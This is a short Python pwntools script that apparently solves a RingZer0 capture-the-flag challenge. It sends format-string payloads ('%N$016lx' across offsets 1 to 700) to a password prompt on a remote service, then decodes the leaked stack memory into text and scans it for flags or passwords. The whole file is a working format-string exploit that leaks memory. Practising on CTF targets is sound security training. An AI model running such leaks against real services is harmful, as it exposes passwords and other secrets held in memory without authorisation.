#!/usr/bin/env python3
from pwn import remote, context
import re
import string
import time

context.log_level = "error"
HOST = "challenges.ringzer0ctf.com"
PORT = 10109


def query(fmt: str) -> str:
    r = remote(HOST, PORT, timeout=10)
    r.recvuntil(b"Password:", timeout=5)
    r.sendline(fmt.encode())
    time.sleep(0.05)
    out = r.recv(timeout=3)
    r.close()
    return out.replace(b"\x00", b"").decode("latin1", "replace").replace("\r", "")


def le_ascii(hexval: str) -> str:
    try:
        v = int(hexval, 16)
    except ValueError:
        return ""
    b = v.to_bytes(8, "little", signed=False)
    return "".join(chr(x) if 32 <= x < 127 else "." for x in b)


def interesting(s: str) -> bool:
    if not s:
        return False
    alpha = sum(c in string.ascii_letters + string.digits + "_-{}" for c in s)
    return alpha >= 4 or "FLAG" in s or "flag" in s


for start in range(1, 701, 25):
    end = min(start + 24, 700)
    parts = [f"%{i}$016lx" for i in range(start, end + 1)]
    fmt = "@@" + ".".join(parts) + "@@"
    out = query(fmt)
    m = re.search(r"@@(.*?)@@", out, re.S)
    if not m:
        print(f"range {start}-{end}: no marker")
        continue
    vals = m.group(1).split(".")
    ascii_line = "".join(le_ascii(v) for v in vals)
    hits = []
    for off, v in enumerate(vals, start):
        a = le_ascii(v)
        if interesting(a):
            hits.append(f"{off}:{v}:{a}")
    if hits or any(x in ascii_line for x in ["FLAG", "flag", "Pass", "Secure", "Remote"]):
        print(f"=== {start}-{end} ===")
        print(ascii_line)
        for h in hits:
            print(h)
